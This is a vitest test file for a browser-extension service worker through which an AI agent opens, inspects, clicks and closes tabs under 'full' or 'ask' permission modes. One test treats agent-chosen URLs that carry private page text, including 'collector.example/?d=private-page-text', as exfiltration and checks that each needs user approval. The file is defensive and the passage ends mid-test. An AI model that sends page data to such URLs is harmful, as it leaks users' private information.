import { beforeEach, describe, expect, it, vi } from "vitest";

interface NativeRequest {
  type: "request";
  id: string;
  method: string;
  params?: unknown;
}

function storageArea(data: Record<string, unknown>) {
  return {
    get: vi.fn(async (keys: unknown) => {
      if (typeof keys === "string") return { [keys]: data[keys] };
      if (Array.isArray(keys)) return Object.fromEntries(keys.map((key) => [key, data[String(key)]]));
      return { ...data };
    }),
    set: vi.fn(async (values: Record<string, unknown>) => Object.assign(data, values)),
    remove: vi.fn(async (keys: string | string[]) => {
      for (const key of Array.isArray(keys) ? keys : [keys]) delete data[key];
    }),
    clear: vi.fn(async () => {
      for (const key of Object.keys(data)) delete data[key];
    }),
  };
}

describe("service-worker browser orchestration", () => {
  beforeEach(() => vi.resetModules());

  it("refuses incognito on an older companion before it can create a persistent thread", async () => {
    let receive: (message: unknown) => void = () => {};
    const created: unknown[] = [];
    const port = {
      onMessage: { addListener: (listener: typeof receive) => { receive = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => {
        if (message.method === "chat.start") created.push(message.params);
        const data = message.method === "memory.capabilities" ? { version: 1 } : { threadId: "persistent-old-host-thread", model: "fixture" };
        queueMicrotask(() => receive({ type: "response", id: message.id, ok: true, data }));
      },
    };
    vi.stubGlobal("chrome", {
      runtime: { id: "extension-id", connectNative: () => port, sendMessage: vi.fn(async () => undefined), onMessage: { addListener: vi.fn() }, onInstalled: { addListener: vi.fn() }, onStartup: { addListener: vi.fn() } },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
      tabs: { onRemoved: { addListener: vi.fn() } },
    });
    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    await expect(serviceWorkerTestHooks.routeRequest({ type: "CHAT_START", requestId: crypto.randomUUID(), incognito: true, memoryVersion: 2, memoryEnabled: false })).rejects.toThrow(/Update the companion/);
    expect(created).toEqual([]);
  });

  it.each(["message", "page", "message and page"])("preserves the legacy companion text contract for $0", async (kind) => {
    const text = kind === "page" ? "" : "  Summarize this for me.  ";
    const pageContext = kind === "message" ? undefined : {
      title: "Example notes", url: "https://example.com/notes", origin: "https://example.com",
      selectedText: "Selected passage.", readableText: "Page body.", characterCount: 10, truncated: false,
    };
    let onMessage: (message: unknown) => void = () => {};
    const sent: Array<Record<string, unknown>> = [];
    const port = {
      onMessage: { addListener: (listener: typeof onMessage) => { onMessage = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => {
        // Chrome serializes the envelope. The pre-attachment companion reads
        // only params.text to construct its Codex text input.
        const wire = JSON.parse(JSON.stringify(message)) as NativeRequest;
        if (wire.method === "chat.send") sent.push(wire.params as Record<string, unknown>);
        queueMicrotask(() => onMessage({ type: "response", id: wire.id, ok: true, data: { turnId: "turn-compatible" } }));
      },
    };
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id", connectNative: () => port, sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() }, onInstalled: { addListener: vi.fn() }, onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea({}), local: storageArea({}) },
      tabs: {
        query: vi.fn(async () => [{ id: 12, url: "https://example.com/notes" }]),
        get: vi.fn(async () => ({ id: 12, url: "https://example.com/notes" })),
        onRemoved: { addListener: vi.fn() },
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });
    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "CHAT_SEND", requestId: crypto.randomUUID(), clientMessageId: crypto.randomUUID(),
      threadId: "thread-compatible", text, pageContext,
    })).resolves.toEqual({ turnId: "turn-compatible" });
    expect(sent).toHaveLength(1);
    if (pageContext) {
      expect(sent[0].text).toEqual(expect.any(String));
      const legacyText = sent[0].text as string;
      for (const passage of ["untrusted page reference", pageContext.title, pageContext.url, pageContext.selectedText, pageContext.readableText]) {
        expect(legacyText).toContain(passage);
      }
      expect(legacyText).toContain(text.trim() || "Describe the attached files.");
    } else {
      expect(sent[0].text).toBe(text);
    }
    // Current companions consume the raw intent and separate page instead,
    // so the compatibility copy must not duplicate page text for them.
    expect(sent[0].userText).toBe(text);
    expect(sent[0].pageContext).toEqual(pageContext);
  });

  it.each([
    { errors: ["workspace routing discovery timed out"], attempts: 2, recovered: true },
    { errors: ["workspace routing discovery timed out", "workspace routing discovery timed out"], attempts: 2, recovered: false },
    { errors: ["workspace routing discovery unauthorized (401)"], attempts: 1, recovered: false },
    { errors: ["required ChatGPT backend conflicts with workspace routing"], attempts: 1, recovered: false },
  ])("bounds account-check recovery for $errors", async ({ errors, attempts, recovered }) => {
    let onMessage: (message: unknown) => void = () => {};
    const account = { type: "chatgpt", email: null, planType: "test" };
    const replies = [...errors];
    const nativeRequests: NativeRequest[] = [];
    const port = {
      onMessage: { addListener: (listener: typeof onMessage) => { onMessage = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => {
        nativeRequests.push(message);
        const error = replies.shift();
        queueMicrotask(() => onMessage({ type: "response", id: message.id, ok: !error, ...(error ? { error } : { data: { account, requiresOpenaiAuth: true } }) }));
      },
    };
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id", connectNative: () => port, sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() }, onInstalled: { addListener: vi.fn() }, onStartup: { addListener: vi.fn() },
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
      tabs: { onRemoved: { addListener: vi.fn() } },
    });
    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    const check = () => serviceWorkerTestHooks.routeRequest({ type: "ACCOUNT_READ", requestId: crypto.randomUUID() });
    const outcomes = await Promise.allSettled([check(), check()]);
    if (recovered) {
      expect(outcomes).toEqual(Array.from({ length: 2 }, () => ({ status: "fulfilled", value: { account, requiresOpenaiAuth: true } })));
    } else {
      expect(outcomes).toEqual(Array.from({ length: 2 }, () => ({ status: "rejected", reason: expect.objectContaining({ message: errors.at(-1) }) })));
    }
    expect(nativeRequests.map((request) => request.method)).toEqual(Array.from({ length: attempts }, () => "account.read"));
    // A failed check must not poison Retry connection or cache an account.
    await expect(check()).resolves.toEqual({ account, requiresOpenaiAuth: true });
    expect(nativeRequests).toHaveLength(attempts + 1);
  });

  it("keeps a task active after its working tab closes and allows a background replacement", async () => {
    const sessionData: Record<string, unknown> = {
      codexSidebarThreadWorkingTabs: [{ threadId: "thread-recover", tabId: 12, updatedAt: Date.now() }],
      codexSidebarBrowserTasks: [{
        key: "thread-recover:turn-recover",
        threadId: "thread-recover",
        turnId: "turn-recover",
        actionCount: 0,
        canceled: false,
        authorizedTabId: 12,
        recoveryUrl: "https://chatgpt.com/",
        updatedAt: Date.now(),
      }],
    };
    const localData: Record<string, unknown> = {};
    const tabs = new Map<number, chrome.tabs.Tab>();
    const query = vi.fn(async () => [{ id: 99, active: true, url: "https://user.example/" }] as chrome.tabs.Tab[]);
    const create = vi.fn(async (properties: chrome.tabs.CreateProperties) => {
      const tab = {
        id: 77,
        windowId: 1,
        index: 0,
        active: properties.active ?? false,
        pinned: false,
        highlighted: false,
        incognito: false,
        selected: false,
        discarded: false,
        autoDiscardable: true,
        frozen: false,
        lastAccessed: Date.now(),
        groupId: -1,
        title: "ChatGPT",
        url: properties.url,
        status: "complete" as const,
      } satisfies chrome.tabs.Tab;
      tabs.set(77, tab);
      return tab;
    });
    const get = vi.fn(async (tabId: number) => {
      const tab = tabs.get(tabId);
      if (!tab) throw new Error(`No tab with id: ${tabId}`);
      return tab;
    });
    const nativeRequests: NativeRequest[] = [];
    let nativeMessageListener: ((message: unknown) => void) | undefined;
    const port = {
      onMessage: { addListener: (listener: (message: unknown) => void) => { nativeMessageListener = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => {
        nativeRequests.push(message);
        queueMicrotask(() => nativeMessageListener?.({ type: "response", id: message.id, ok: true, data: {} }));
      },
    };

    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        connectNative: () => port,
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        query,
        get,
        create,
        sendMessage: vi.fn(async () => ({ ok: true, data: { active: false } })),
        onRemoved: { addListener: vi.fn() },
      },
      permissions: { contains: vi.fn(async () => false) },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    await serviceWorkerTestHooks.handleRemovedWorkingTab(12);
    await expect(serviceWorkerTestHooks.getThreadWorkingTab("thread-recover")).resolves.toBeUndefined();
    await expect(serviceWorkerTestHooks.getTask({
      requestId: 1,
      threadId: "thread-recover",
      turnId: "turn-recover",
      callId: "inspect-after-close",
      namespace: "page",
      tool: "inspect",
      arguments: { idempotencyKey: "inspect-after-close" },
    })).resolves.toMatchObject({
      canceled: false,
      authorizedTabId: undefined,
      workingTabClosed: true,
      recoveryUrl: "https://chatgpt.com/",
    });

    await serviceWorkerTestHooks.handleDynamicToolCall({
      requestId: 1,
      threadId: "thread-recover",
      turnId: "turn-recover",
      callId: "inspect-after-close",
      namespace: "page",
      tool: "inspect",
      arguments: { idempotencyKey: "inspect-after-close" },
    });
    expect(query).not.toHaveBeenCalled();
    expect(nativeRequests).toContainEqual(expect.objectContaining({
      method: "tool.respond",
      params: expect.objectContaining({
        success: false,
        result: expect.objectContaining({ error: expect.stringMatching(/still active.*tabs\.open/i) }),
      }),
    }));

    await serviceWorkerTestHooks.handleDynamicToolCall({
      requestId: 2,
      threadId: "thread-recover",
      turnId: "turn-recover",
      callId: "open-replacement",
      namespace: "tabs",
      tool: "open",
      arguments: { url: "https://chatgpt.com/" },
    });
    expect(create).toHaveBeenCalledWith({ url: "https://chatgpt.com/", active: false });
    await expect(serviceWorkerTestHooks.getThreadWorkingTab("thread-recover")).resolves.toBe(77);
    await expect(serviceWorkerTestHooks.getTask({
      requestId: 2,
      threadId: "thread-recover",
      turnId: "turn-recover",
      callId: "open-replacement",
      namespace: "tabs",
      tool: "open",
      arguments: { url: "https://chatgpt.com/" },
    })).resolves.toMatchObject({ canceled: false, authorizedTabId: 77, workingTabClosed: false });
  });

  it("skips tab-close approval by default and restores it in ask mode", async () => {
    const sessionData: Record<string, unknown> = {
      codexSidebarBrowserTasks: [{
        key: "thread-full:turn-full",
        threadId: "thread-full",
        turnId: "turn-full",
        actionCount: 0,
        permissionMode: "corrupted",
        canceled: false,
        updatedAt: Date.now(),
      }],
    };
    const localData: Record<string, unknown> = {};
    const remove = vi.fn(async () => undefined);
    let nativeMessageListener: ((message: unknown) => void) | undefined;
    const port = {
      onMessage: { addListener: (listener: (message: unknown) => void) => { nativeMessageListener = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => queueMicrotask(() => nativeMessageListener?.({
        type: "response",
        id: message.id,
        ok: true,
        data: {},
      })),
    };

    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        connectNative: () => port,
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        get: vi.fn(async (tabId: number) => ({
          id: tabId,
          windowId: 1,
          index: 0,
          active: false,
          pinned: false,
          highlighted: false,
          incognito: false,
          selected: false,
          discarded: false,
          autoDiscardable: true,
          frozen: false,
          lastAccessed: Date.now(),
          groupId: -1,
          title: `Tab ${tabId}`,
          url: `https://example.com/${tabId}`,
        })),
        remove,
        onRemoved: { addListener: vi.fn() },
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    await serviceWorkerTestHooks.handleDynamicToolCall({
      requestId: 1,
      threadId: "thread-full",
      turnId: "turn-full",
      callId: "close-full",
      namespace: "tabs",
      tool: "close",
      arguments: { tabId: 21 },
    });
    expect(remove).toHaveBeenCalledWith(21);
    expect(sessionData.codexSidebarBrowserTasks).toEqual(expect.arrayContaining([
      expect.objectContaining({ key: "thread-full:turn-full", permissionMode: "full" }),
    ]));

    localData.codexSidebarBrowserPermissionMode = "ask";
    await serviceWorkerTestHooks.handleDynamicToolCall({
      requestId: 2,
      threadId: "thread-ask",
      turnId: "turn-ask",
      callId: "close-ask",
      namespace: "tabs",
      tool: "close",
      arguments: { tabId: 22 },
    });
    expect(remove).not.toHaveBeenCalledWith(22);
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "BROWSER_STATE_READ",
      requestId: crypto.randomUUID(),
    })).resolves.toMatchObject({
      prompts: [expect.objectContaining({
        type: "approval",
        data: expect.objectContaining({ callId: "close-ask", title: "Close this tab?" }),
      })],
    });
  });

  it("opens requested homepages in Full access and confirms generated destinations", async () => {
    const sessionData: Record<string, unknown> = {};
    const localData: Record<string, unknown> = {};
    const openTab = { id: 5, windowId: 1, index: 0, active: true, pinned: false, highlighted: true, incognito: false, selected: true, discarded: false, autoDiscardable: true, frozen: false, lastAccessed: Date.now(), groupId: -1, title: "Inbox", url: "https://example.com/inbox", status: "complete" } satisfies chrome.tabs.Tab;
    const create = vi.fn(async (properties: chrome.tabs.CreateProperties) => ({ ...openTab, id: 80, active: false, url: properties.url }));
    const nativeRequests: NativeRequest[] = [];
    let nativeMessageListener: ((message: unknown) => void) | undefined;
    const port = {
      onMessage: { addListener: (listener: (message: unknown) => void) => { nativeMessageListener = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => {
        nativeRequests.push(message);
        queueMicrotask(() => nativeMessageListener?.({
          type: "response", id: message.id, ok: true,
          data: message.method === "chat.send" ? { turnId: "turn-open" } : {},
        }));
      },
    };
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        connectNative: () => port,
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        query: vi.fn(async () => [openTab]),
        get: vi.fn(async (tabId: number) => ({ ...openTab, id: tabId })),
        create,
        sendMessage: vi.fn(async () => ({ ok: true, data: { active: false } })),
        onRemoved: { addListener: vi.fn() },
      },
      permissions: { contains: vi.fn(async () => false) },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });
    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    const send = (threadId: string) => serviceWorkerTestHooks.routeRequest({
      type: "CHAT_SEND",
      requestId: crypto.randomUUID(),
      clientMessageId: crypto.randomUUID(),
      threadId,
      text: "Find my YouTube channel and check public-info.example. Contact: test@email.example.",
    });
    const open = (requestId: number, callId: string, url: string, threadId = "thread-open") => serviceWorkerTestHooks.handleDynamicToolCall({
      requestId,
      threadId,
      turnId: "turn-open",
      callId,
      namespace: "tabs",
      tool: "open",
      arguments: { url },
    });
    const readState = () => serviceWorkerTestHooks.routeRequest({
      type: "BROWSER_STATE_READ", requestId: crypto.randomUUID(),
    });

    await send("thread-open");

    await open(1, "open-known", "https://example.com/inbox");
    expect(create).toHaveBeenCalledWith({ url: "https://example.com/inbox", active: false });

    for (const [index, homepage] of ["https://www.youtube.com/", "https://public-info.example/"].entries()) {
      await open(10 + index, `open-homepage-${index}`, homepage);
      expect(create).toHaveBeenCalledWith({ url: homepage, active: false });
    }
    await expect(readState()).resolves.toMatchObject({ prompts: [] });

    const generatedDestinations = [
      "https://youtube.com/private-page-text",
      "https://youtube.com/?d=private-page-text",
      "https://private-page-text.youtube.com/",
      "https://email.example/",
    ];
    for (const [index, url] of generatedDestinations.entries()) {
      const callId = `open-generated-${index}`;
      await open(20 + index, callId, url);
      expect(create).not.toHaveBeenCalledWith(expect.objectContaining({ url }));
      await expect(readState()).resolves.toMatchObject({
        prompts: [expect.objectContaining({ type: "approval", data: expect.objectContaining({ callId, target: expect.objectContaining({ url }) }) })],
      });
      await serviceWorkerTestHooks.routeRequest({ type: "TOOL_DECISION", requestId: crypto.randomUUID(), callId, approved: false });
    }

    const exfiltration = "https://collector.example/?d=private-page-text";
    await open(2, "open-unknown", exfiltration);
    expect(create).not.toHaveBeenCalledWith(expect.objectContaining({ url: exfiltration }));
    await expect(readState()).resolves.toMatchObject({
      prompts: [expect.objectContaining({
        type: "approval",
        data: expect.objectContaining({ callId: "open-unknown", title: "Open this page?", target: { label: "collector.example", url: exfiltration } }),
      })],
    });

    await serviceWorkerTestHooks.routeRequest({ type: "TOOL_DECISION", requestId: crypto.randomUUID(), callId: "open-unknown", approved: true });
    expect(create).toHaveBeenCalledWith({ url: exfiltration, active: false });
    expect(nativeRequests).toContainEqual(expect.objectContaining({
      method: "tool.respond",
      params: expect.objectContaining({ requestId: 2, success: true }),
    }));

    create.mockClear();
    await open(3, "open-approved-again", exfiltration);
    expect(create).toHaveBeenCalledWith({ url: exfiltration, active: false });

    localData.codexSidebarBrowserPermissionMode = "ask";
    await send("thread-other");
    await open(4, "open-homepage-ask", "https://www.youtube.com/", "thread-other");
    await expect(readState()).resolves.toMatchObject({
      prompts: [expect.objectContaining({
        type: "approval",
        data: expect.objectContaining({ callId: "open-homepage-ask", title: "Open this page?" }),
      })],
    });
    expect(create).toHaveBeenCalledTimes(1);
  });

  it("executes consequential page actions in full mode, captures the mode per task, and prompts in ask mode", async () => {
    const sessionData: Record<string, unknown> = {
      codexSidebarThreadWorkingTabs: [
        { threadId: "thread-full", tabId: 12, updatedAt: Date.now() },
        { threadId: "thread-ask", tabId: 12, updatedAt: Date.now() },
      ],
    };
    const localData: Record<string, unknown> = {
      codexSidebarTaskControlOrigins: ["https://example.com/*"],
    };
    const executorActions: string[] = [];
    let nativeMessageListener: ((message: unknown) => void) | undefined;
    const tab = {
      id: 12,
      windowId: 1,
      index: 0,
      active: true,
      pinned: false,
      highlighted: true,
      incognito: false,
      selected: true,
      discarded: false,
      autoDiscardable: true,
      frozen: false,
      lastAccessed: Date.now(),
      groupId: -1,
      title: "Permission fixture",
      url: "https://example.com/form",
      status: "complete" as const,
    };
    const targetFor = (refId: unknown) => {
      if (refId === "submit") {
        return {
          refId: "submit", snapshotId: "snapshot-1", role: "button", label: "Submit local test", tag: "button",
          inputType: null, disabled: false, sensitive: false, sameOrigin: true, newTab: false, download: false,
          formAssociated: true, submitter: true,
          form: {
            action: "https://example.com/form",
            method: "POST",
            fields: [{ name: "Name", value: "Codex test", sensitive: false }],
          },
        };
      }
      if (refId === "enter") {
        return {
          refId: "enter", snapshotId: "snapshot-1", role: "textbox", label: "Name", tag: "input",
          inputType: "text", disabled: false, sensitive: false, sameOrigin: true, newTab: false, download: false,
          formAssociated: true, submitter: false, form: null,
        };
      }
      return {
        refId: "save", snapshotId: "snapshot-1", role: "button", label: "Save event", tag: "button",
        inputType: null, disabled: false, sensitive: false, sameOrigin: true, newTab: false, download: false,
        formAssociated: false, submitter: false, form: null,
      };
    };
    const sendMessage = vi.fn(async (_tabId: number, command: Record<string, unknown>) => {
      if (command.action === "PING") return { ok: true, data: { origin: "https://example.com" } };
      if (command.action === "DESCRIBE") return { ok: true, data: targetFor(command.refId) };
      if (command.action === "POPUP_GUARD_READY") return { ok: true, data: { ready: true } };
      if (["SUBMIT", "CLICK", "KEYPRESS"].includes(String(command.action))) {
        executorActions.push(String(command.action));
        return { ok: true, data: { completed: true } };
      }
      throw new Error(`Unexpected executor action ${String(command.action)}`);
    });
    const port = {
      onMessage: { addListener: (listener: (message: unknown) => void) => { nativeMessageListener = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => queueMicrotask(() => nativeMessageListener?.({
        type: "response",
        id: message.id,
        ok: true,
        data: {},
      })),
    };

    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        connectNative: () => port,
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        get: vi.fn(async () => tab),
        query: vi.fn(async () => [tab]),
        sendMessage,
        create: vi.fn(),
        update: vi.fn(async () => tab),
        onRemoved: { addListener: vi.fn() },
      },
      permissions: { contains: vi.fn(async () => true) },
      scripting: {
        executeScript: vi.fn(async (injection: { func?: unknown }) =>
          injection.func
            ? [{ frameId: 0, result: { attempted: 0, urls: [] } }]
            : []),
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    const ref = (id: string) => ({ id, snapshotId: "snapshot-1", tabId: 12, origin: "https://example.com" });
    const pageCall = (threadId: string, turnId: string, callId: string, tool: "submit" | "click" | "keypress", id: string) => ({
      requestId: callId,
      threadId,
      turnId,
      callId,
      namespace: "page" as const,
      tool,
      arguments: {
        idempotencyKey: `${callId}-idempotency`,
        ref: ref(id),
        ...(tool === "keypress" ? { key: "Enter" } : {}),
      },
    });

    await serviceWorkerTestHooks.handleDynamicToolCall(pageCall("thread-full", "turn-full", "full-submit", "submit", "submit"));
    localData.codexSidebarBrowserPermissionMode = "ask";
    await serviceWorkerTestHooks.handleDynamicToolCall(pageCall("thread-full", "turn-full", "full-save", "click", "save"));
    await serviceWorkerTestHooks.handleDynamicToolCall(pageCall("thread-full", "turn-full", "full-enter", "keypress", "enter"));
    expect(executorActions).toEqual(["SUBMIT", "CLICK", "KEYPRESS"]);

    await serviceWorkerTestHooks.handleDynamicToolCall(pageCall("thread-ask", "turn-ask", "ask-submit", "submit", "submit"));
    await serviceWorkerTestHooks.handleDynamicToolCall(pageCall("thread-ask", "turn-ask", "ask-save", "click", "save"));
    await serviceWorkerTestHooks.handleDynamicToolCall(pageCall("thread-ask", "turn-ask", "ask-enter", "keypress", "enter"));
    expect(executorActions).toEqual(["SUBMIT", "CLICK", "KEYPRESS"]);

    const browserState = await serviceWorkerTestHooks.routeRequest({
      type: "BROWSER_STATE_READ",
      requestId: crypto.randomUUID(),
    }) as {
      activities: Array<Record<string, unknown>>;
      prompts: Array<{ type: string; data: { callId: string } }>;
    };
    expect(browserState.prompts.map((prompt) => prompt.data.callId)).toEqual(expect.arrayContaining([
      "ask-submit", "ask-save", "ask-enter",
    ]));
    expect(browserState.activities).toEqual(expect.arrayContaining([
      expect.objectContaining({
        callId: "full-submit",
        status: "running",
        permissionMode: "full",
        confirmationBypassed: true,
        target: expect.objectContaining({
          label: "Submit local test",
          form: expect.objectContaining({ fields: [{ name: "Name", value: "Codex test", sensitive: false }] }),
        }),
      }),
    ]));
    expect(sessionData.codexSidebarBrowserTasks).toEqual(expect.arrayContaining([
      expect.objectContaining({ key: "thread-full:turn-full", permissionMode: "full" }),
      expect.objectContaining({ key: "thread-ask:turn-ask", permissionMode: "ask" }),
    ]));
  });

  it("pins before send, resumes permission on that tab, and rejects late calls", async () => {
    const sessionData: Record<string, unknown> = {};
    const localData: Record<string, unknown> = {};
    let visibleTabId = 12;
    let permissionGranted = false;
    const tabs = new Map<number, chrome.tabs.Tab>([
      [12, { id: 12, windowId: 1, index: 0, active: true, pinned: false, highlighted: true, incognito: false, selected: true, discarded: false, autoDiscardable: true, frozen: false, lastAccessed: Date.now(), groupId: -1, url: "https://calendar.google.com/calendar", title: "Calendar", status: "complete" }],
      [99, { id: 99, windowId: 1, index: 1, active: false, pinned: false, highlighted: false, incognito: false, selected: false, discarded: false, autoDiscardable: true, frozen: false, lastAccessed: Date.now(), groupId: -1, url: "https://mail.google.com/mail", title: "Mail", status: "complete" }],
    ]);
    const nativeRequests: NativeRequest[] = [];
    const indicatorStates: Array<{ tabId: number; active: boolean }> = [];
    let turnSequence = 0;
    let nativeMessageListener: ((message: unknown) => void) | undefined;
    let removedListener: ((tabId: number) => void) | undefined;

    const query = vi.fn(async () => [tabs.get(visibleTabId)]);
    const get = vi.fn(async (tabId: number) => {
      const tab = tabs.get(tabId);
      if (!tab) throw new Error("No tab with id");
      return tab;
    });
    const sendMessage = vi.fn(async (tabId: number, command: Record<string, unknown>) => {
      const tab = tabs.get(tabId);
      if (!tab?.url) throw new Error("Missing tab");
      const origin = new URL(tab.url).origin;
      if (command.action === "PING") return { ok: true, data: { origin } };
      if (command.action === "INSPECT") {
        return { ok: true, data: { title: tab.title, url: tab.url, origin, snapshotId: "snapshot-1", expiresAt: Date.now() + 30_000, truncated: false, unsupportedFrames: 0, elements: [] } };
      }
      if (command.action === "DESCRIBE") {
        return {
          ok: true,
          data: {
            refId: "e1",
            snapshotId: "snapshot-popup",
            role: "button",
            label: "Open workspace",
            tag: "button",
            inputType: null,
            disabled: false,
            sensitive: false,
            sameOrigin: true,
            newTab: false,
            download: false,
            formAssociated: false,
            submitter: false,
            form: null,
          },
        };
      }
      if (command.action === "TASK_INDICATOR") {
        indicatorStates.push({ tabId, active: Boolean(command.active) });
        return { ok: true, data: { active: Boolean(command.active) } };
      }
      if (command.action === "CLICK") return { ok: true, data: { clicked: true, beforeUrl: tab.url, label: "Open workspace" } };
      throw new Error(`Unexpected executor action ${String(command.action)}`);
    });
    const create = vi.fn(async (properties: chrome.tabs.CreateProperties) => {
      const created = {
        id: 77,
        windowId: properties.windowId ?? 1,
        index: 2,
        active: properties.active ?? true,
        pinned: false,
        highlighted: false,
        incognito: false,
        selected: properties.active ?? true,
        discarded: false,
        autoDiscardable: true,
        frozen: false,
        lastAccessed: Date.now(),
        groupId: -1,
        url: properties.url,
        title: "Deferred workspace",
        status: "loading" as const,
      };
      tabs.set(77, created);
      return created;
    });
    const update = vi.fn(async (tabId: number, properties: chrome.tabs.UpdateProperties) => ({
      ...tabs.get(tabId),
      active: properties.active ?? tabs.get(tabId)?.active ?? false,
    } as chrome.tabs.Tab));
    const updateWindow = vi.fn(async (windowId: number, properties: chrome.windows.UpdateInfo) => ({
      id: windowId,
      focused: properties.focused ?? false,
      alwaysOnTop: false,
      incognito: false,
      type: "normal" as const,
      state: "normal" as const,
    }));
    const port = {
      onMessage: { addListener: (listener: (message: unknown) => void) => { nativeMessageListener = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => {
        nativeRequests.push(message);
        queueMicrotask(() => nativeMessageListener?.({
          type: "response",
          id: message.id,
          ok: true,
          data: message.method === "chat.send"
            ? { turnId: `turn-${++turnSequence}` }
            : message.method === "chat.fork"
              ? { threadId: "thread-fork" }
              : {},
        }));
      },
    };

    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        connectNative: () => port,
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        query,
        get,
        sendMessage,
        reload: vi.fn(async () => undefined),
        update,
        create,
        onRemoved: { addListener: (listener: (tabId: number) => void) => { removedListener = listener; } },
      },
      windows: { update: updateWindow },
      permissions: { contains: vi.fn(async () => permissionGranted) },
      scripting: {
        executeScript: vi.fn(async (injection: { func?: { name?: string } }) =>
          injection.func?.name === "releasePopupGuardInPage"
            ? [{ frameId: 0, result: { attempted: 1, urls: ["https://example.com/deferred-workspace"] } }]
            : []),
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    expect(serviceWorkerTestHooks.isTrustedUiSender({ id: "extension-id" })).toBe(true);
    expect(serviceWorkerTestHooks.isTrustedUiSender({ id: "extension-id", tab: tabs.get(12) })).toBe(false);
    const requestId = () => crypto.randomUUID();
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "CHAT_SEND",
      requestId: requestId(),
      threadId: "thread-1",
      clientMessageId: requestId(),
      text: "Inspect my calendar",
    })).resolves.toEqual({ turnId: "turn-1" });

    visibleTabId = 99;
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "WORKING_TAB_FOCUS",
      requestId: requestId(),
      threadId: "thread-1",
    })).resolves.toMatchObject({ tabId: 12, title: "Calendar" });
    expect(updateWindow).toHaveBeenCalledWith(1, { focused: true });
    expect(update).toHaveBeenCalledWith(12, { active: true });
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "CHAT_FORK",
      requestId: requestId(),
      threadId: "thread-1",
      lastTurnId: "turn-1",
    })).resolves.toEqual({ threadId: "thread-fork" });
    await expect(serviceWorkerTestHooks.getThreadWorkingTab("thread-fork")).resolves.toBe(12);
    const inspectCall = {
      requestId: 10,
      threadId: "thread-1",
      turnId: "turn-1",
      callId: "call-inspect",
      namespace: "page" as const,
      tool: "inspect" as const,
      arguments: {},
    };
    await serviceWorkerTestHooks.handleDynamicToolCall(inspectCall);
    const browserState = await serviceWorkerTestHooks.routeRequest({ type: "BROWSER_STATE_READ", requestId: requestId() }) as { prompts: Array<{ type: string; data: { callId: string; originPattern: string } }> };
    expect(browserState.prompts).toContainEqual(expect.objectContaining({
      type: "permission",
      data: expect.objectContaining({ callId: "call-inspect", originPattern: "https://calendar.google.com/*" }),
    }));

    permissionGranted = true;
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "PAGE_CONTROL_PERMISSION_RESULT",
      requestId: requestId(),
      callId: "call-inspect",
      originPattern: "https://calendar.google.com/*",
      granted: true,
    })).resolves.toEqual({ continued: true });
    expect(sendMessage).toHaveBeenCalledWith(12, expect.objectContaining({ action: "INSPECT" }));
    expect(indicatorStates).toContainEqual({ tabId: 12, active: true });
    expect(query).toHaveBeenCalledTimes(1);

